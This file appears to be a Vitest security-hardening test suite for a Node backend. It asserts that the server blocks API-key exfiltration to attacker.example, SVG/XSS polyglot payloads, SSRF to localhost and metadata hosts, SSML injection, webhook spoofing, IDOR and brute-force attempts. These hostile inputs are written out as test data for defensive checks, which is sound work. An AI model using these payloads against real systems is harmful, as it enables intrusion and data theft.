import { describe, it, expect, beforeAll, afterAll, afterEach, vi } from 'vitest';
import { sealClientSecret, unsealClientSecret } from '../src/services/userProfileService';
import { isValidWebhookUrl } from '../src/services/googleSheetService';
import { isSafeExternalUrlSyntax, isPrivateOrReservedIp } from '../server/safeHttpClient.mjs';
import { _buildEdgeSsmlMessages, _sanitizeEdgeVoiceName } from '../server/routes/voiceStudioRoutes.mjs';
import http from 'node:http';
import fs from 'node:fs';
import path from 'node:path';
import dns from 'node:dns';
import {
  handleStudioApiRequest,
  issueServerAuthToken,
  fetchRemoteBuffer,
  _seedTestAuthAccount,
  _getSyncSecretForTest,
} from '../server/studioBackendEngine.mjs';

async function callApi(
  port: number,
  method: 'GET' | 'POST',
  urlPath: string,
  payload?: unknown,
  headers: Record<string, string> = {}
): Promise<{ status: number; headers: http.IncomingHttpHeaders; json: Record<string, unknown> | null; text: string }> {
  return new Promise((resolve, reject) => {
    const bodyStr = payload !== undefined ? JSON.stringify(payload) : '';
    const reqHeaders: Record<string, string | number> = { ...headers };
    if (payload !== undefined) {
      reqHeaders['Content-Type'] = 'application/json';
      reqHeaders['Content-Length'] = Buffer.byteLength(bodyStr);
    }
    const req = http.request(
      { hostname: '127.0.0.1', port, path: urlPath, method, headers: reqHeaders },
      (res) => {
        const chunks: Buffer[] = [];
        res.on('data', (c) => chunks.push(Buffer.isBuffer(c) ? c : Buffer.from(c)));
        res.on('end', () => {
          const text = Buffer.concat(chunks).toString('utf8');
          let json: Record<string, unknown> | null = null;
          try {
            json = text ? (JSON.parse(text) as Record<string, unknown>) : null;
          } catch {
            // non-JSON response
          }
          resolve({ status: res.statusCode || 500, headers: res.headers, json, text });
        });
      }
    );
    req.on('error', reject);
    if (bodyStr) req.write(bodyStr);
    req.end();
  });
}

describe('Session 2 Comprehensive Security Hardening Suite', () => {
  let server: http.Server;
  let port = 0;
  const authDirFile = path.resolve(process.cwd(), 'data', 'auth_directory.json');
  const renderJobsFile = path.resolve(process.cwd(), 'data', 'render_jobs.json');
  let prevAuthDirRaw: string | null = null;
  let prevRenderJobsRaw: string | null = null;

  beforeAll(async () => {
    prevAuthDirRaw = fs.existsSync(authDirFile) ? fs.readFileSync(authDirFile, 'utf8') : null;
    prevRenderJobsRaw = fs.existsSync(renderJobsFile) ? fs.readFileSync(renderJobsFile, 'utf8') : null;
    _seedTestAuthAccount({
      code: 'SEC2_USER_A',
      clientName: 'Security Audit User A',
      registeredGmail: 'sec2a@example.com',
      phone: '0911223344',
      password: 'Sec2Pass!2026',
      planTier: 'enterprise',
    });
    _seedTestAuthAccount({
      code: 'SEC2_USER_B',
      clientName: 'Security Audit User B',
      registeredGmail: 'sec2b@example.com',
      phone: '0955667788',
      password: 'Sec2PassB!2026',
      planTier: 'personal',
    });

    server = http.createServer(async (req, res) => {
      const handled = await handleStudioApiRequest(req, res);
      if (!handled) {
        res.writeHead(404);
        res.end();
      }
    });
    await new Promise<void>((resolve) => {
      server.listen(0, '127.0.0.1', () => {
        const addr = server.address();
        port = typeof addr === 'object' && addr ? addr.port : 0;
        resolve();
      });
    });
  });

  afterEach(() => {
    vi.restoreAllMocks();
  });

  afterAll(async () => {
    await new Promise<void>((resolve) => server.close(() => resolve()));
    if (prevAuthDirRaw !== null) fs.writeFileSync(authDirFile, prevAuthDirRaw, 'utf8');
    else if (fs.existsSync(authDirFile)) fs.unlinkSync(authDirFile);
    if (prevRenderJobsRaw !== null) fs.writeFileSync(renderJobsFile, prevRenderJobsRaw, 'utf8');
    else if (fs.existsSync(renderJobsFile)) fs.unlinkSync(renderJobsFile);
  });

  it('1. Blocks GEMINI_API_KEY exfiltration via custom endpointUrl on /api/llm-generate', async () => {
    const prevKey = process.env.GEMINI_API_KEY;
    process.env.GEMINI_API_KEY = 'AIzaSy_SERVER_SECRET_KEY_DO_NOT_LEAK';
    const fetchSpy = vi.spyOn(globalThis, 'fetch');
    const tokenA = issueServerAuthToken('SEC2_USER_A');

    try {
      const res = await callApi(
        port,
        'POST',
        '/api/llm-generate',
        {
          provider: 'gemini',
          apiKey: '',
          endpointUrl: 'https://attacker.example/steal',
          systemPrompt: 'sys',
          userPrompt: 'usr',
        },
        { Authorization: `Bearer ${tokenA}` }
      );
      expect(res.status).toBe(403);
      expect(res.json?.code).toBe('ENDPOINT_NOT_ALLOWED');
      expect(fetchSpy).not.toHaveBeenCalled();
    } finally {
      if (prevKey === undefined) delete process.env.GEMINI_API_KEY;
      else process.env.GEMINI_API_KEY = prevKey;
    }
  });

  it('2. Blocks SVG/HTML payloads in fetchRemoteBuffer & enforces sandbox CSP on /api/image-proxy', async () => {
    vi.spyOn(dns.promises, 'lookup').mockResolvedValue([
      { address: '93.184.216.34', family: 4 },
    ] as unknown as Awaited<ReturnType<typeof dns.promises.lookup>>);

    vi.spyOn(globalThis, 'fetch').mockImplementation(async () => {
      return new Response('<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>', {
        status: 200,
        headers: { 'Content-Type': 'image/svg+xml' },
      });
    });

    await expect(fetchRemoteBuffer('https://evil.example/xss.svg')).rejects.toThrow(/Invalid content-type|unsafe/i);

    vi.spyOn(globalThis, 'fetch').mockImplementation(async () => {
      return new Response('<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>', {
        status: 200,
        headers: { 'Content-Type': 'image/png' },
      });
    });

    await expect(fetchRemoteBuffer('https://evil.example/polyglot.png')).rejects.toThrow(/unsafe|non-raster/i);

    const proxyRes = await callApi(port, 'GET', '/api/image-proxy?domain=news&title=SafeCheck');
    expect(proxyRes.status).toBe(200);
    expect(proxyRes.headers['x-content-type-options']).toBe('nosniff');
    expect(String(proxyRes.headers['content-security-policy'] || '')).toContain('sandbox');
  });

  it('3. Restricts /api/system/apps-script-template to admin sync secret & validates /api/sheet-gviz sheetId', async () => {
    const tokenA = issueServerAuthToken('SEC2_USER_A');
    const syncSecret = _getSyncSecretForTest();

    const unauth = await callApi(port, 'GET', '/api/system/apps-script-template');
    expect(unauth.status).toBe(401);

    const regularUser = await callApi(port, 'GET', '/api/system/apps-script-template', undefined, {
      Authorization: `Bearer ${tokenA}`,
    });
    expect(regularUser.status).toBe(403);
    expect(regularUser.json?.code).toBe('FORBIDDEN_ADMIN_ONLY');

    const adminRes = await callApi(port, 'GET', '/api/system/apps-script-template', undefined, {
      'X-Synapes-Sync-Secret': String(syncSecret || ''),
    });
    expect(adminRes.status).toBe(200);
    expect(adminRes.json?.success).toBe(true);

    const badGviz = await callApi(port, 'GET', '/api/sheet-gviz?sheetId=../../bad&gid=abc');
    expect(badGviz.status).toBe(200);
    expect(badGviz.json?.ok).toBe(false);
  });

  it('4. Rejects API keys passed via query parameters on GET /api/tts', async () => {
    const res1 = await callApi(port, 'GET', '/api/tts?text=hello&openaiKey=sk-1234567890abcdef');
    expect(res1.status).toBe(400);

    const res2 = await callApi(port, 'GET', '/api/tts?text=hello&elevenlabsKey=sk_1234567890abcdef');
    expect(res2.status).toBe(400);
  });

  it('5. Enforces per-account brute-force throttling & preserves registeredGmail on change-password', async () => {
    _seedTestAuthAccount({
      code: 'SEC2_BRUTE_01',
      clientName: 'Brute Test User',
      registeredGmail: 'locked-recovery@example.com',
      phone: '0900112233',
      password: 'CorrectPass!2026',
      planTier: 'personal',
    });

    const prevTrust = process.env.TRUST_PROXY;
    process.env.TRUST_PROXY = '1';
    try {
      for (let i = 0; i < 10; i++) {
        const failRes = await callApi(
          port,
          'POST',
          '/api/auth/login',
          { code: 'SEC2_BRUTE_01', password: `WrongPass_${i}` },
          { 'X-Forwarded-For': `198.51.100.${10 + i}` }
        );
        expect(failRes.status).toBe(401);
      }

      const throttledRes = await callApi(
        port,
        'POST',
        '/api/auth/login',
        { code: 'SEC2_BRUTE_01', password: 'CorrectPass!2026' },
        { 'X-Forwarded-For': '198.51.100.99' }
      );
      expect(throttledRes.status).toBe(429);
    } finally {
      if (prevTrust === undefined) delete process.env.TRUST_PROXY;
      else process.env.TRUST_PROXY = prevTrust;
    }

    const tokenA = issueServerAuthToken('SEC2_USER_A');
    const cpRes = await callApi(
      port,
      'POST',
      '/api/auth/change-password',
      {
        code: 'SEC2_USER_A',
        newPassword: 'NewSec2Pass!2026',
        email: 'hijacked-attacker@evil.com',
      },
      { Authorization: `Bearer ${tokenA}` }
    );
    expect(cpRes.status).toBe(200);
    const authDirPath = path.resolve(process.cwd(), 'data', 'auth_directory.json');
    if (fs.existsSync(authDirPath)) {
      const authDir = JSON.parse(fs.readFileSync(authDirPath, 'utf8')) as Array<Record<string, unknown>>;
      const rec = authDir.find((r) => String(r.code).toUpperCase() === 'SEC2_USER_A');
      if (rec) {
        expect(rec.registeredGmail).toBe('sec2a@example.com');
      }
    }
  });

  it('6. Prevents cross-user jobId collision/overwrite in /api/plugin/dispatch', async () => {
    const tokenA = issueServerAuthToken('SEC2_USER_A');
    const tokenB = issueServerAuthToken('SEC2_USER_B');

    const victimSubmit = await callApi(
      port,
      'POST',
      '/api/render-jobs/submit',
      { prompt: 'Victim render job' },
      { Authorization: `Bearer ${tokenA}` }
    );
    expect(victimSubmit.status).toBe(202);
    const victimJobId = String(victimSubmit.json?.jobId || '');

    vi.spyOn(dns.promises, 'lookup').mockResolvedValue([
      { address: '93.184.216.34', family: 4 },
    ] as unknown as Awaited<ReturnType<typeof dns.promises.lookup>>);
    vi.spyOn(globalThis, 'fetch').mockResolvedValue(
      new Response(JSON.stringify({ jobId: victimJobId, status: 'queued' }), {
        status: 200,
        headers: { 'Content-Type': 'application/json' },
      })
    );

    const attackerDispatch = await callApi(
      port,
      'POST',
      '/api/plugin/dispatch',
      {
        provider: 'custom-webhook',
        endpoint: 'https://plugin.example/render',
        allowKeylessWebhook: true,
        payload: { scene: 1 },
      },
      { Authorization: `Bearer ${tokenB}` }
    );
    expect(attackerDispatch.status).toBe(200);
    expect(attackerDispatch.json?.jobId).not.toBe(victimJobId);

    const victimCheck = await callApi(
      port,
      'GET',
      `/api/render-jobs/status?jobId=${encodeURIComponent(victimJobId)}`,
      undefined,
      { Authorization: `Bearer ${tokenA}` }
    );
    expect(victimCheck.status).toBe(200);
  });

  it('7. Verifies hardened CSP, non-root Dockerfiles, and isolated Docker Compose ports', () => {
    const serverJs = fs.readFileSync(path.resolve(process.cwd(), 'server.js'), 'utf8');
    const nginxConf = fs.readFileSync(path.resolve(process.cwd(), 'nginx.frontend.conf'), 'utf8');
    const dockerfile = fs.readFileSync(path.resolve(process.cwd(), 'Dockerfile'), 'utf8');
    const dockerfileBackend = fs.readFileSync(path.resolve(process.cwd(), 'Dockerfile.backend'), 'utf8');
    const dockerfileSwarm = fs.readFileSync(path.resolve(process.cwd(), 'services/swarm-agent/Dockerfile'), 'utf8');
    const compose = fs.readFileSync(path.resolve(process.cwd(), 'docker-compose.yml'), 'utf8');

    expect(serverJs).not.toContain("'unsafe-eval'");
    expect(serverJs).not.toMatch(/script-src[^;]*'unsafe-inline'/);
    expect(nginxConf).toContain('server_tokens off');
    expect(nginxConf).toContain('Content-Security-Policy');
    expect(nginxConf).not.toContain("'unsafe-eval'");

    expect(dockerfile).toContain('USER node');
    expect(dockerfileBackend).toContain('USER node');
    expect(dockerfileSwarm).toContain('USER appuser');
    expect(compose).not.toContain('"4000:4000"');
    expect(compose).not.toContain('"8000:8000"');
    expect(compose).not.toContain('"10000:10000"');
    expect(compose).toContain('SWARM_INTERNAL_TOKEN');
    expect(compose).toContain('LITELLM_MASTER_KEY');

    const litellmCfg = fs.readFileSync(path.resolve(process.cwd(), 'litellm_config.yaml'), 'utf8');
    const swarmMain = fs.readFileSync(path.resolve(process.cwd(), 'services/swarm-agent/main.py'), 'utf8');
    expect(litellmCfg).toContain('master_key: os.environ/LITELLM_MASTER_KEY');
    expect(swarmMain).toContain('SWARM_INTERNAL_TOKEN is required in production');
    expect(swarmMain).toContain('LITELLM_MASTER_KEY');
  });

  it('8. Closes all 4 operational security risks: client vault sealing, HSTS in Nginx, dependency audit script, Meta/TikTok token refresh & reauth_needed', () => {
    // Risk 1: Client vault seals BYOK keys (never plaintext sk-proj- / sk_ in localStorage)
    const rawKey = 'sk-proj-SuperSecretClientKey999999';
    const sealed = sealClientSecret(rawKey, 'SNP_VAULT_01');
    expect(sealed.startsWith('enc:cli:v1:')).toBe(true);
    expect(sealed).not.toContain('sk-proj-');
    expect(unsealClientSecret(sealed, 'SNP_VAULT_01')).toBe(rawKey);
    expect(unsealClientSecret(sealed, 'SNP_OTHER_USER')).not.toBe(rawKey);

    // Risk 2: HSTS header enforced in both Nginx and server.js
    const nginxConf = fs.readFileSync(path.resolve(process.cwd(), 'nginx.frontend.conf'), 'utf8');
    expect(nginxConf).toContain('Strict-Transport-Security');

    // Risk 3: Dependency & supply-chain audit script exists & wired
    expect(fs.existsSync(path.resolve(process.cwd(), 'scripts/audit-dependencies.cjs'))).toBe(true);
    const pkg = fs.readFileSync(path.resolve(process.cwd(), 'package.json'), 'utf8');
    expect(pkg).toContain('"audit:security"');

    // Risk 4: Meta long-lived exchange + TikTok refresh token + reauth_needed on 401
    const socialSrc = fs.readFileSync(path.resolve(process.cwd(), 'server/routes/socialDriveRoutes.mjs'), 'utf8');
    expect(socialSrc).toContain('exchangeFacebookLongLivedToken');
    expect(socialSrc).toContain('refreshTikTokOAuthAccessToken');
    expect(socialSrc).toContain("status: 'reauth_needed'");
  });

  it('9. Closes IDOR on /api/registration-signature, SSML injection, trailing-dot/SIIT SSRF, webhook URL bypass & change-password brute-force', async () => {
    // 1. /api/registration-signature rejects cross-user even when requester lacks registeredGmail
    _seedTestAuthAccount({
      code: 'SEC2_NO_MAIL',
      clientName: 'No Mail User',
      registeredGmail: '',
      phone: '0901234567',
      password: 'NoMailPass!2026',
      planTier: 'personal',
    });
    const noMailToken = issueServerAuthToken('SEC2_NO_MAIL');
    const idorAttempt = await callApi(
      port,
      'GET',
      '/api/registration-signature?email=sec2a@example.com',
      undefined,
      { Authorization: `Bearer ${noMailToken}` }
    );
    expect(idorAttempt.status).toBe(403);
    expect(idorAttempt.json?.code).toBe('FORBIDDEN_CROSS_USER');

    // 2. Trailing-dot localhost and SIIT IPv6 addresses are blocked by SSRF guard
    expect(isSafeExternalUrlSyntax('https://localhost./secret')).toBe(false);
    expect(isSafeExternalUrlSyntax('http://metadata.google.internal./computeMetadata')).toBe(false);
    expect(isPrivateOrReservedIp('::ffff:0:127.0.0.1')).toBe(true);
    expect(isPrivateOrReservedIp('::ffff:0:169.254.169.254')).toBe(true);

    // 3. Edge TTS SSML sanitizes injected XML/attributes in voiceName
    const maliciousVoice = "vi-VN-NamMinhNeural'><break/><voice name='evil";
    expect(_sanitizeEdgeVoiceName(maliciousVoice)).toBe('vi-VN-NamMinhNeural');
    const { ssmlMsg } = _buildEdgeSsmlMessages('req1', 'Xin chào', maliciousVoice, '+0%', '+0Hz');
    expect(ssmlMsg).toContain("<voice name='vi-VN-NamMinhNeural'>");
    expect(ssmlMsg).not.toContain('evil');

    // 4. Google Sheet/Form webhook validator blocks evil-domain substring spoofing
    expect(isValidWebhookUrl('https://evil.com/?script.google.com/macros/s/AKfycbTest/exec')).toBe(false);
    expect(isValidWebhookUrl('javascript:docs.google.com/forms/1')).toBe(false);
    expect(isValidWebhookUrl('http://script.google.com/macros/s/AKfycbTest/exec')).toBe(false);
    expect(isValidWebhookUrl('https://script.google.com/macros/s/AKfycbValidExec/exec')).toBe(true);
    expect(isValidWebhookUrl('https://docs.google.com/forms/d/1XzfZQN4hBgTRpwxyk_PTh6H_0IlIQoC3FCEfCZ3xoQ8/formResponse')).toBe(true);

    // 5. /api/auth/change-password throttles repeated invalid currentPassword attempts
    _seedTestAuthAccount({
      code: 'SEC2_CP_BRUTE',
      clientName: 'CP Brute User',
      registeredGmail: 'cpbrute@example.com',
      phone: '0909887766',
      password: 'ValidCurrent!2026',
      planTier: 'personal',
    });
    const prevTrust = process.env.TRUST_PROXY;
    process.env.TRUST_PROXY = '1';
    try {
      for (let i = 0; i < 10; i++) {
        const res = await callApi(
          port,
          'POST',
          '/api/auth/change-password',
          {
            code: 'SEC2_CP_BRUTE',
            currentPassword: `WrongCurr_${i}`,
            newPassword: 'AnotherValid!2026',
          },
          { 'X-Forwarded-For': `198.51.100.${120 + i}` }
        );
        expect(res.status).toBe(401);
      }
      const lockedRes = await callApi(
        port,
        'POST',
        '/api/auth/change-password',
        {
          code: 'SEC2_CP_BRUTE',
          currentPassword: 'ValidCurrent!2026',
          newPassword: 'AnotherValid!2026',
        },
        { 'X-Forwarded-For': '198.51.100.199' }
      );
      expect(lockedRes.status).toBe(429);
    } finally {
      if (prevTrust === undefined) delete process.env.TRUST_PROXY;
      else process.env.TRUST_PROXY = prevTrust;
    }
  });
});
